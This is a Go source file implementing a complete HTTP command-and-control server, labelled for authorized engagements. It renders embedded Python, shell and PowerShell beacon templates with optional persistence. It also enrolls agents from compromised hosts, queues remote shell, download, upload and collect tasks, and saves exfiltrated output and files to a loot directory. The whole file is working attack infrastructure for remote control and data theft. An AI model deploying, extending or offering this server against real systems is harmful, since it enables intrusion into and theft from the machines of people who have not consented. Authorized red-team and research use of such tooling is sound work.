// Package c2 implements a lightweight HTTP command-and-control (C2) server for
// authorized engagements. It is pure Go standard library: a threaded HTTP server
// with an in-memory registry of agents, queued tasks and collected results (loot).
package c2

import (
	"crypto/rand"
	"crypto/subtle"
	"embed"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

// TaskKinds lists the supported task kinds.
var TaskKinds = []string{"collect", "download", "ping", "shell", "upload"}

// MaxResultChars caps stored task output.
const MaxResultChars = 400_000

//go:embed payloads/*
var payloadFS embed.FS

func mustPayload(name string) string {
	b, err := payloadFS.ReadFile("payloads/" + name)
	if err != nil {
		return ""
	}
	return string(b)
}

// Beacon templates for the generated payloads.
var (
	PyBeacon = mustPayload("py_beacon.py")
	SHBeacon = mustPayload("sh_beacon.sh")
	PSBeacon = mustPayload("ps_beacon.ps1")
)

// Render substitutes the template placeholders for a beacon script.
func Render(template, url, token string, interval, jitter float64, persist bool) string {
	persistText := "False"
	if persist {
		persistText = "True"
	}
	out := strings.ReplaceAll(template, "__URL__", strings.TrimRight(url, "/"))
	out = strings.ReplaceAll(out, "__TOKEN__", token)
	out = strings.ReplaceAll(out, "__INTERVAL__", pyFloat(interval))
	out = strings.ReplaceAll(out, "__JITTER__", pyFloat(jitter))
	out = strings.ReplaceAll(out, "__PERSIST__", persistText)
	return out
}

// PyFloat formats a float like Python's str(float).
func pyFloat(v float64) string {
	if v == float64(int64(v)) && v > -1e15 && v < 1e15 {
		return strconv.FormatFloat(v, 'f', 1, 64)
	}
	return strconv.FormatFloat(v, 'g', -1, 64)
}

// PyRepr renders a string like Python's repr().
func pyStrRepr(s string) string {
	if !strings.Contains(s, "'") {
		return "'" + strings.ReplaceAll(s, "\\", "\\\\") + "'"
	}
	if !strings.Contains(s, "\"") {
		return "\"" + strings.ReplaceAll(s, "\\", "\\\\") + "\""
	}
	return "'" + strings.ReplaceAll(strings.ReplaceAll(s, "\\", "\\\\"), "'", "\\'") + "'"
}

func now() string {
	return time.Now().UTC().Format("2006-01-02T15:04:05+00:00")
}

func randHex(n int) string {
	buf := make([]byte, n)
	_, _ = rand.Read(buf)
	return fmt.Sprintf("%x", buf)
}

func tokenURLSafe(n int) string {
	buf := make([]byte, n)
	_, _ = rand.Read(buf)
	return base64.RawURLEncoding.EncodeToString(buf)
}

// Agent is a registered beacon.
type Agent struct {
	ID           string
	Secret       string
	Hostname     string
	Username     string
	OS           string
	Arch         string
	PID          int
	Interval     float64
	RemoteAddr   string
	RegisteredAt string
	LastSeen     string
	LastSeenTS   float64
}

// ToDict converts the agent to a JSON-friendly map.
func (a *Agent) ToDict() map[string]any {
	return map[string]any{
		"id":            a.ID,
		"hostname":      a.Hostname,
		"username":      a.Username,
		"os":            a.OS,
		"arch":          a.Arch,
		"pid":           a.PID,
		"interval":      a.Interval,
		"remote_addr":   a.RemoteAddr,
		"registered_at": a.RegisteredAt,
		"last_seen":     a.LastSeen,
		"last_seen_ts":  a.LastSeenTS,
	}
}

// Task is a queued command for an agent.
type Task struct {
	ID          int
	AgentID     string
	Kind        string
	Payload     map[string]any
	Status      string
	Output      string
	ExitCode    *int
	CreatedAt   string
	DeliveredAt *string
	CompletedAt *string
	LootFile    string
}

// ToDict converts the task to a JSON-friendly map.
func (t *Task) ToDict(includeOutput bool) map[string]any {
	payload := t.Payload
	if t.Kind == "upload" {
		cp := map[string]any{}
		for k, v := range t.Payload {
			if k != "content_b64" {
				cp[k] = v
			}
		}
		payload = cp
	}
	var exit any
	if t.ExitCode != nil {
		exit = *t.ExitCode
	}
	var delivered, completed any
	if t.DeliveredAt != nil {
		delivered = *t.DeliveredAt
	}
	if t.CompletedAt != nil {
		completed = *t.CompletedAt
	}
	data := map[string]any{
		"id":           t.ID,
		"agent_id":     t.AgentID,
		"kind":         t.Kind,
		"status":       t.Status,
		"exit_code":    exit,
		"created_at":   t.CreatedAt,
		"delivered_at": delivered,
		"completed_at": completed,
		"loot_file":    t.LootFile,
		"payload":      payload,
	}
	if includeOutput {
		data["output"] = t.Output
	}
	return data
}

// C2KeyError mirrors Python's KeyError (unknown agent).
type C2KeyError struct{ Msg string }

func (e *C2KeyError) Error() string { return pyStrRepr(e.Msg) }

// C2ValueError mirrors Python's ValueError.
type C2ValueError struct{ Msg string }

func (e *C2ValueError) Error() string { return e.Msg }

// State is the thread-safe in-memory state shared by the HTTP handler and tools.
type State struct {
	Token     string
	LootDir   string
	mu        sync.Mutex
	agents    map[string]*Agent
	agentList []string
	tasks     map[int]*Task
	taskOrder []int
	nextTask  int
	nextAgent int
	StartedAt string
}

// NewState creates the state and loot directory.
func NewState(token, lootDir string) *State {
	if lootDir != "" {
		_ = os.MkdirAll(lootDir, 0o755)
	}
	return &State{
		Token: token, LootDir: lootDir,
		agents: map[string]*Agent{}, tasks: map[int]*Task{},
		nextTask: 1, nextAgent: 1, StartedAt: now(),
	}
}

func toInt(v any) int {
	switch x := v.(type) {
	case int:
		return x
	case int64:
		return int(x)
	case float64:
		return int(x)
	case json.Number:
		n, _ := x.Int64()
		return int(n)
	case string:
		n, _ := strconv.Atoi(strings.TrimSpace(x))
		return n
	case bool:
		if x {
			return 1
		}
		return 0
	}
	return 0
}

func toFloat(v any) float64 {
	switch x := v.(type) {
	case float64:
		return x
	case int:
		return float64(x)
	case int64:
		return float64(x)
	case json.Number:
		f, _ := x.Float64()
		return f
	case string:
		f, _ := strconv.ParseFloat(strings.TrimSpace(x), 64)
		return f
	}
	return 0
}

func truncRunes(s string, n int) string {
	r := []rune(s)
	if len(r) <= n {
		return s
	}
	return string(r[:n])
}

// RegisterAgent enrolls a new agent and returns it.
func (s *State) RegisterAgent(info map[string]any, remoteAddr string) *Agent {
	s.mu.Lock()
	defer s.mu.Unlock()
	agentID := fmt.Sprintf("a%02d%s", s.nextAgent, randHex(2))
	s.nextAgent++
	pid := 0
	if v, ok := info["pid"]; ok && v != nil {
		pid = toInt(v)
	}
	interval := 5.0
	if v, ok := info["interval"]; ok && v != nil {
		if f := toFloat(v); f != 0 {
			interval = f
		}
	}
	str := func(key string, limit int) string {
		v, ok := info[key]
		if !ok || v == nil {
			return ""
		}
		return truncRunes(fmt.Sprint(v), limit)
	}
	ts := now()
	a := &Agent{
		ID: agentID, Secret: tokenURLSafe(24),
		Hostname: str("hostname", 120), Username: str("username", 120),
		OS: str("os", 160), Arch: str("arch", 40), PID: pid, Interval: interval,
		RemoteAddr: remoteAddr, RegisteredAt: ts, LastSeen: ts,
		LastSeenTS: float64(time.Now().UnixNano()) / 1e9,
	}
	s.agents[a.ID] = a
	s.agentList = append(s.agentList, a.ID)
	return a
}

// Checkin marks pending tasks as delivered and returns them.
func (s *State) Checkin(agentID, remoteAddr string) ([]map[string]any, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	agent, ok := s.agents[agentID]
	if !ok {
		return nil, false
	}
	agent.LastSeen = now()
	agent.LastSeenTS = float64(time.Now().UnixNano()) / 1e9
	if remoteAddr != "" {
		agent.RemoteAddr = remoteAddr
	}
	out := []map[string]any{}
	for _, id := range s.taskOrder {
		task := s.tasks[id]
		if task.AgentID == agentID && task.Status == "pending" {
			task.Status = "delivered"
			ts := now()
			task.DeliveredAt = &ts
			out = append(out, map[string]any{"id": task.ID, "kind": task.Kind, "payload": task.Payload})
		}
	}
	return out, true
}

// Authenticate verifies agent credentials.
func (s *State) Authenticate(agentID, secret string) (*Agent, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	agent, ok := s.agents[agentID]
	if !ok {
		return nil, false
	}
	if subtle.ConstantTimeCompare([]byte(secret), []byte(agent.Secret)) != 1 {
		return nil, false
	}
	return agent, true
}

// OperatorOK checks the operator token.
func (s *State) OperatorOK(supplied string) bool {
	return subtle.ConstantTimeCompare([]byte(supplied), []byte(s.Token)) == 1
}

// QueueTask queues a task for an agent.
func (s *State) QueueTask(agentID, kind string, payload map[string]any) (*Task, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if _, ok := s.agents[agentID]; !ok {
		return nil, &C2KeyError{Msg: fmt.Sprintf("Unknown agent id %s", pyStrRepr(agentID))}
	}
	valid := false
	for _, k := range TaskKinds {
		if k == kind {
			valid = true
			break
		}
	}
	if !valid {
		return nil, &C2ValueError{Msg: fmt.Sprintf("Unknown task kind %s; use one of %s", pyStrRepr(kind), strings.Join(TaskKinds, ", "))}
	}
	if payload == nil {
		payload = map[string]any{}
	}
	nowStr := now()
	t := &Task{ID: s.nextTask, AgentID: agentID, Kind: kind, Payload: payload, Status: "pending", CreatedAt: nowStr}
	s.tasks[t.ID] = t
	s.taskOrder = append(s.taskOrder, t.ID)
	s.nextTask++
	return t, nil
}

func safeLootName(remote string) string {
	base := filepath.Base(strings.ReplaceAll(remote, "\\", "/"))
	if base == "" || base == "." || base == "/" {
		return "download.bin"
	}
	return base
}

// RecordResult stores a task result and saves loot where applicable.
func (s *State) RecordResult(agentID string, taskID int, ok bool, output string, exitCode *int) *Task {
	s.mu.Lock()
	defer s.mu.Unlock()
	task, exists := s.tasks[taskID]
	if !exists || task.AgentID != agentID {
		return nil
	}
	task.Output = truncRunes(output, MaxResultChars)
	task.ExitCode = exitCode
	if ok {
		task.Status = "done"
	} else {
		task.Status = "error"
	}
	ts := now()
	task.CompletedAt = &ts
	if s.LootDir != "" && (task.Kind == "collect" || task.Kind == "download") {
		func() {
			defer func() {
				if rec := recover(); rec != nil {
					task.LootFile = fmt.Sprintf("(failed to save loot: %v)", rec)
				}
			}()
			if task.Kind == "download" && ok {
				raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(task.Output))
				if err != nil {
					task.LootFile = fmt.Sprintf("(failed to save loot: %v)", err)
					return
				}
				remote := "download.bin"
				if v, ok := task.Payload["remote_path"]; ok && v != nil && fmt.Sprint(v) != "" {
					remote = fmt.Sprint(v)
				}
				name := safeLootName(remote)
				lootPath := filepath.Join(s.LootDir, fmt.Sprintf("task%d_%s_%s", task.ID, agentID, name))
				if err := os.WriteFile(lootPath, raw, 0o644); err != nil {
					task.LootFile = fmt.Sprintf("(failed to save loot: %v)", err)
					return
				}
				task.LootFile = lootPath
				return
			}
			lootPath := filepath.Join(s.LootDir, fmt.Sprintf("task%d_%s_%s.txt", task.ID, agentID, task.Kind))
			if err := os.WriteFile(lootPath, []byte(task.Output), 0o644); err != nil {
				task.LootFile = fmt.Sprintf("(failed to save loot: %v)", err)
				return
			}
			task.LootFile = lootPath
		}()
	}
	if agent, ok := s.agents[agentID]; ok {
		agent.LastSeen = now()
		agent.LastSeenTS = float64(time.Now().UnixNano()) / 1e9
	}
	return task
}

func isAlnum(r rune) bool {
	return (r >= '0' && r <= '9') || (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || r > 127
}

// SaveUpload stores a raw uploaded file into loot and returns its path.
func (s *State) SaveUpload(agentID, filename string, data []byte) (string, error) {
	if s.LootDir == "" {
		return "", errors.New("No loot directory configured")
	}
	base := filepath.Base(strings.ReplaceAll(filename, "\\", "/"))
	var b strings.Builder
	for _, r := range base {
		if isAlnum(r) || r == '.' || r == '_' || r == '-' {
			b.WriteRune(r)
		}
	}
	safe := b.String()
	if safe == "" {
		safe = "upload.bin"
	}
	_ = os.MkdirAll(s.LootDir, 0o755)
	p := filepath.Join(s.LootDir, fmt.Sprintf("upload_%s_%d_%s", agentID, time.Now().Unix(), safe))
	if err := os.WriteFile(p, data, 0o644); err != nil {
		return "", err
	}
	return p, nil
}

// Status returns the operator summary.
func (s *State) Status() map[string]any {
	s.mu.Lock()
	defer s.mu.Unlock()
	nowTS := float64(time.Now().UnixNano()) / 1e9
	agents := []map[string]any{}
	for _, id := range s.agentList {
		agent := s.agents[id]
		data := agent.ToDict()
		threshold := agent.Interval * 3
		if threshold < 30 {
			threshold = 30
		}
		data["online"] = (nowTS - agent.LastSeenTS) < threshold
		pending, delivered, done := 0, 0, 0
		for _, tid := range s.taskOrder {
			t := s.tasks[tid]
			if t.AgentID != agent.ID {
				continue
			}
			switch t.Status {
			case "pending":
				pending++
			case "delivered":
				delivered++
			case "done":
				done++
			}
		}
		data["pending_tasks"] = pending
		data["delivered_tasks"] = delivered
		data["done_tasks"] = done
		agents = append(agents, data)
	}
	counts := map[string]int{"pending": 0, "delivered": 0, "done": 0, "error": 0}
	for _, tid := range s.taskOrder {
		t := s.tasks[tid]
		if _, ok := counts[t.Status]; ok {
			counts[t.Status]++
		}
	}
	return map[string]any{
		"started_at":  s.StartedAt,
		"agents":      agents,
		"agent_count": len(agents),
		"task_counts": counts,
		"loot_dir":    s.LootDir,
	}
}

// ListTasks lists tasks optionally filtered by agent.
func (s *State) ListTasks(agentID string, includeOutput bool) []map[string]any {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := []map[string]any{}
	for _, id := range s.taskOrder {
		t := s.tasks[id]
		if agentID != "" && t.AgentID != agentID {
			continue
		}
		out = append(out, t.ToDict(includeOutput))
	}
	return out
}

// ListResults lists completed results newer than sinceID.
func (s *State) ListResults(agentID string, sinceID int) []map[string]any {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := []map[string]any{}
	for _, id := range s.taskOrder {
		t := s.tasks[id]
		if (t.Status == "done" || t.Status == "error") && t.ID > sinceID && (agentID == "" || t.AgentID == agentID) {
			out = append(out, t.ToDict(true))
		}
	}
	return out
}

// LootFiles lists loot files as maps {name,size,path}.
func (s *State) LootFiles() []map[string]any {
	files := []map[string]any{}
	if s.LootDir == "" {
		return files
	}
	entries, err := os.ReadDir(s.LootDir)
	if err != nil {
		return files
	}
	names := []string{}
	for _, e := range entries {
		if !e.IsDir() {
			names = append(names, e.Name())
		}
	}
	sort.Strings(names)
	for _, name := range names {
		info, err := os.Stat(filepath.Join(s.LootDir, name))
		if err != nil {
			continue
		}
		files = append(files, map[string]any{"name": name, "size": info.Size(), "path": filepath.Join(s.LootDir, name)})
	}
	return files
}

// --------------------------------------------------------------------------- HTTP server

type apiHandler struct {
	state *State
}

func writeJSON(w http.ResponseWriter, code int, payload any) {
	raw, err := json.Marshal(payload)
	if err != nil {
		raw = []byte(fmt.Sprintf("%v", payload))
	}
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.Header().Set("Content-Length", strconv.Itoa(len(raw)))
	w.Header().Set("Connection", "close")
	w.WriteHeader(code)
	_, _ = w.Write(raw)
}

func readBody(r *http.Request) []byte {
	if r.ContentLength <= 0 && r.Body == nil {
		return nil
	}
	limit := int64(8 * 1024 * 1024)
	raw, _ := io.ReadAll(io.LimitReader(r.Body, limit))
	return raw
}

func readJSONObject(r *http.Request) map[string]any {
	raw := readBody(r)
	if len(raw) == 0 {
		return map[string]any{}
	}
	var data map[string]any
	dec := json.NewDecoder(strings.NewReader(string(raw)))
	dec.UseNumber()
	if err := dec.Decode(&data); err != nil || data == nil {
		return map[string]any{}
	}
	return data
}

func (h *apiHandler) operatorOK(r *http.Request) bool {
	supplied := r.Header.Get("X-C2-Token")
	if supplied == "" {
		auth := r.Header.Get("Authorization")
		if strings.HasPrefix(strings.ToLower(auth), "bearer ") {
			supplied = strings.TrimSpace(auth[7:])
		}
	}
	return h.state.OperatorOK(supplied)
}

func (h *apiHandler) agent(r *http.Request) (*Agent, bool) {
	return h.state.Authenticate(r.Header.Get("X-Agent-Id"), r.Header.Get("X-Agent-Secret"))
}

func queryFirst(r *http.Request, key string) string {
	vals := r.URL.Query()
	if vs, ok := vals[key]; ok && len(vs) > 0 {
		return vs[0]
	}
	return ""
}

func truthy(v any, def bool) bool {
	if v == nil {
		return def
	}
	switch x := v.(type) {
	case bool:
		return x
	case string:
		return x != ""
	case json.Number:
		f, err := x.Float64()
		return err == nil && f != 0
	case float64:
		return x != 0
	case int:
		return x != 0
	}
	return true
}

func (h *apiHandler) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	path := r.URL.Path
	if r.Method == http.MethodGet {
		h.handleGet(w, r, path)
		return
	}
	if r.Method == http.MethodPost {
		h.handlePost(w, r, path)
		return
	}
	writeJSON(w, 404, map[string]any{"error": "not found"})
}

func (h *apiHandler) handleGet(w http.ResponseWriter, r *http.Request, path string) {
	s := h.state
	if path == "/api/health" {
		writeJSON(w, 200, map[string]any{"ok": true, "service": "redalert-c2", "time": now()})
		return
	}
	switch path {
	case "/api/status", "/api/agents", "/api/tasks", "/api/results", "/api/loot":
		if !h.operatorOK(r) {
			writeJSON(w, 401, map[string]any{"error": "operator token required (X-C2-Token header)"})
			return
		}
		switch path {
		case "/api/status":
			writeJSON(w, 200, s.Status())
		case "/api/agents":
			st := s.Status()
			writeJSON(w, 200, map[string]any{"agents": st["agents"]})
		case "/api/tasks":
			agentID := queryFirst(r, "agent_id")
			if agentID == "" {
				// No agent filter: list all.
				writeJSON(w, 200, map[string]any{"tasks": s.ListTasks("", false)})
			} else {
				writeJSON(w, 200, map[string]any{"tasks": s.ListTasks(agentID, false)})
			}
		case "/api/results":
			agentID := queryFirst(r, "agent_id")
			sinceID, _ := strconv.Atoi(queryFirst(r, "since_id"))
			writeJSON(w, 200, map[string]any{"results": s.ListResults(agentID, sinceID)})
		case "/api/loot":
			writeJSON(w, 200, map[string]any{"loot_dir": s.LootDir, "files": s.LootFiles()})
		}
		return
	}
	writeJSON(w, 404, map[string]any{"error": "not found"})
}

func remoteHost(r *http.Request) string {
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return r.RemoteAddr
	}
	return host
}

func (h *apiHandler) handlePost(w http.ResponseWriter, r *http.Request, path string) {
	s := h.state
	remote := remoteHost(r)
	switch path {
	case "/api/register":
		data := readJSONObject(r)
		enroll := r.Header.Get("X-Enroll-Token")
		if enroll == "" {
			if v, ok := data["token"]; ok && v != nil {
				enroll = fmt.Sprint(v)
			}
		}
		if !s.OperatorOK(enroll) {
			writeJSON(w, 401, map[string]any{"error": "invalid enrollment token"})
			return
		}
		agent := s.RegisterAgent(data, remote)
		writeJSON(w, 200, map[string]any{"agent_id": agent.ID, "secret": agent.Secret, "poll_interval": agent.Interval})
		return
	case "/api/checkin":
		agent, ok := h.agent(r)
		if !ok {
			writeJSON(w, 401, map[string]any{"error": "agent authentication failed"})
			return
		}
		tasks, _ := s.Checkin(agent.ID, remote)
		if tasks == nil {
			tasks = []map[string]any{}
		}
		writeJSON(w, 200, map[string]any{"tasks": tasks, "time": now()})
		return
	case "/api/result":
		agent, ok := h.agent(r)
		if !ok {
			writeJSON(w, 401, map[string]any{"error": "agent authentication failed"})
			return
		}
		data := readJSONObject(r)
		tidVal, hasTID := data["task_id"]
		if !hasTID || tidVal == nil {
			writeJSON(w, 400, map[string]any{"error": "task_id required"})
			return
		}
		taskID, parseOK := parseStrictInt(tidVal)
		if !parseOK {
			writeJSON(w, 400, map[string]any{"error": "task_id required"})
			return
		}
		okVal, hasOK := data["ok"]
		ok = true
		if hasOK {
			ok = truthy(okVal, true)
		}
		output := ""
		if v, exists := data["output"]; exists && v != nil {
			output = fmt.Sprint(v)
		}
		var exitPtr *int
		if v, exists := data["exit_code"]; exists && v != nil {
			switch x := v.(type) {
			case json.Number:
				if n, err := x.Int64(); err == nil {
					nv := int(n)
					exitPtr = &nv
				}
			case float64:
				nv := int(x)
				exitPtr = &nv
			case int:
				nv := x
				exitPtr = &nv
			}
		}
		task := s.RecordResult(agent.ID, taskID, ok, output, exitPtr)
		if task == nil {
			writeJSON(w, 404, map[string]any{"error": "unknown task"})
			return
		}
		writeJSON(w, 200, map[string]any{"ok": true, "task_id": task.ID, "status": task.Status})
		return
	case "/api/upload":
		agent, ok := h.agent(r)
		if !ok {
			writeJSON(w, 401, map[string]any{"error": "agent authentication failed"})
			return
		}
		filename := r.Header.Get("X-Filename")
		if filename == "" {
			filename = "upload.bin"
		}
		saved, err := s.SaveUpload(agent.ID, filename, readBody(r))
		if err != nil {
			writeJSON(w, 500, map[string]any{"error": err.Error()})
			return
		}
		writeJSON(w, 200, map[string]any{"ok": true, "path": saved})
		return
	case "/api/task":
		if !h.operatorOK(r) {
			writeJSON(w, 401, map[string]any{"error": "operator token required"})
			return
		}
		data := readJSONObject(r)
		agentID := ""
		if v, ok := data["agent_id"]; ok && v != nil {
			agentID = fmt.Sprint(v)
		}
		kind := "shell"
		if v, ok := data["kind"]; ok && v != nil {
			kind = fmt.Sprint(v)
		}
		payload := map[string]any{}
		if v, ok := data["payload"]; ok && v != nil {
			if m, isMap := v.(map[string]any); isMap {
				payload = m
			}
		}
		task, err := s.QueueTask(agentID, kind, payload)
		if err != nil {
			var ke *C2KeyError
			var ve *C2ValueError
			if errors.As(err, &ke) {
				writeJSON(w, 404, map[string]any{"error": err.Error()})
			} else if errors.As(err, &ve) {
				writeJSON(w, 400, map[string]any{"error": err.Error()})
			} else {
				writeJSON(w, 400, map[string]any{"error": err.Error()})
			}
			return
		}
		writeJSON(w, 200, map[string]any{"task": task.ToDict(true)})
		return
	}
	writeJSON(w, 404, map[string]any{"error": "not found"})
}

func parseStrictInt(v any) (int, bool) {
	switch x := v.(type) {
	case json.Number:
		n, err := x.Int64()
		if err != nil {
			return 0, false
		}
		return int(n), true
	case float64:
		return int(x), true
	case int:
		return x, true
	case string:
		n, err := strconv.Atoi(strings.TrimSpace(x))
		if err != nil {
			return 0, false
		}
		return n, true
	}
	return 0, false
}

// --------------------------------------------------------------------------- server wrapper

// Server is a lifecycle wrapper around a background HTTP server.
type Server struct {
	mu      sync.Mutex
	lootDir string
	httpd   *http.Server
	ln      net.Listener
	state   *State
	host    string
	port    int
}

// NewServer creates a server bound to an optional loot directory.
func NewServer(lootDir string) *Server {
	return &Server{lootDir: lootDir}
}

// Running reports whether the listener is active.
func (s *Server) Running() bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.httpd != nil
}

// State returns the current state (may be nil).
func (s *Server) State() *State {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.state
}

// Token returns the current operator token.
func (s *Server) Token() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.state == nil {
		return ""
	}
	return s.state.Token
}

// LootDir returns the configured loot directory.
func (s *Server) LootDir() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.state != nil {
		return s.state.LootDir
	}
	return ""
}

// Start launches the HTTP listener and returns info.
func (s *Server) Start(host string, port int, token, lootDir string) (map[string]any, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.httpd != nil {
		return s.infoLocked(), nil
	}
	token = strings.TrimSpace(token)
	if token == "" {
		token = tokenURLSafe(18)
	}
	if lootDir != "" {
		s.lootDir = lootDir
	}
	st := NewState(token, s.lootDir)
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return nil, err
	}
	s.state = st
	s.ln = ln
	s.host = host
	if tcpAddr, ok := ln.Addr().(*net.TCPAddr); ok {
		s.port = tcpAddr.Port
	}
	srv := &http.Server{Handler: &apiHandler{state: st}}
	s.httpd = srv
	go func() {
		_ = srv.Serve(ln)
	}()
	return s.infoLocked(), nil
}

func (s *Server) infoLocked() map[string]any {
	if s.httpd == nil || s.state == nil {
		return map[string]any{"running": false}
	}
	displayHost := s.host
	if displayHost == "0.0.0.0" || displayHost == "::" {
		displayHost = "127.0.0.1"
	}
	return map[string]any{
		"running":    true,
		"host":       s.host,
		"port":       s.port,
		"url":        fmt.Sprintf("http://%s:%d", displayHost, s.port),
		"bind_url":   fmt.Sprintf("http://%s:%d", s.host, s.port),
		"token":      s.state.Token,
		"loot_dir":   s.state.LootDir,
		"started_at": s.state.StartedAt,
	}
}

// Info returns the server info map.
func (s *Server) Info() map[string]any {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.infoLocked()
}

// Stop shuts down the listener.
func (s *Server) Stop() {
	s.mu.Lock()
	srv := s.httpd
	ln := s.ln
	s.httpd = nil
	s.ln = nil
	s.mu.Unlock()
	if srv != nil {
		_ = srv.Close()
	}
	if ln != nil {
		_ = ln.Close()
	}
}

// Status returns the state status merged with server info.
func (s *Server) Status() map[string]any {
	s.mu.Lock()
	st := s.state
	info := s.infoLocked()
	s.mu.Unlock()
	if st == nil {
		return map[string]any{"running": false, "agents": []map[string]any{}, "agent_count": 0, "task_counts": map[string]int{}}
	}
	data := st.Status()
	for k, v := range info {
		data[k] = v
	}
	return data
}

// QueueTask queues a task via the operator helper.
func (s *Server) QueueTask(agentID, kind string, payload map[string]any) (map[string]any, error) {
	s.mu.Lock()
	st := s.state
	s.mu.Unlock()
	if st == nil {
		return nil, errors.New("C2 server is not running; start it first.")
	}
	t, err := st.QueueTask(agentID, kind, payload)
	if err != nil {
		return nil, err
	}
	return t.ToDict(true), nil
}

// Task returns a task by id.
func (s *Server) Task(taskID int) map[string]any {
	s.mu.Lock()
	st := s.state
	s.mu.Unlock()
	if st == nil {
		return nil
	}
	st.mu.Lock()
	defer st.mu.Unlock()
	t, ok := st.tasks[taskID]
	if !ok {
		return nil
	}
	return t.ToDict(true)
}

// Results returns completed results.
func (s *Server) Results(agentID string, sinceID int) []map[string]any {
	s.mu.Lock()
	st := s.state
	s.mu.Unlock()
	if st == nil {
		return []map[string]any{}
	}
	return st.ListResults(agentID, sinceID)
}

// Tasks returns all tasks optionally filtered by agent.
func (s *Server) Tasks(agentID string) []map[string]any {
	s.mu.Lock()
	st := s.state
	s.mu.Unlock()
	if st == nil {
		return []map[string]any{}
	}
	return st.ListTasks(agentID, false)
}

// LatestResultID returns the highest task id.
func (s *Server) LatestResultID() int {
	s.mu.Lock()
	st := s.state
	s.mu.Unlock()
	if st == nil {
		return 0
	}
	st.mu.Lock()
	defer st.mu.Unlock()
	max := 0
	for _, id := range st.taskOrder {
		if id > max {
			max = id
		}
	}
	return max
}

// WaitForResult polls until the task completes or the timeout elapses.
func (s *Server) WaitForResult(taskID int, timeout float64) map[string]any {
	deadline := time.Now().Add(time.Duration(timeout * float64(time.Second)))
	for {
		task := s.Task(taskID)
		if task == nil {
			return nil
		}
		status, _ := task["status"].(string)
		if status == "done" || status == "error" {
			return task
		}
		if !time.Now().Before(deadline) {
			return task
		}
		time.Sleep(250 * time.Millisecond)
	}
}
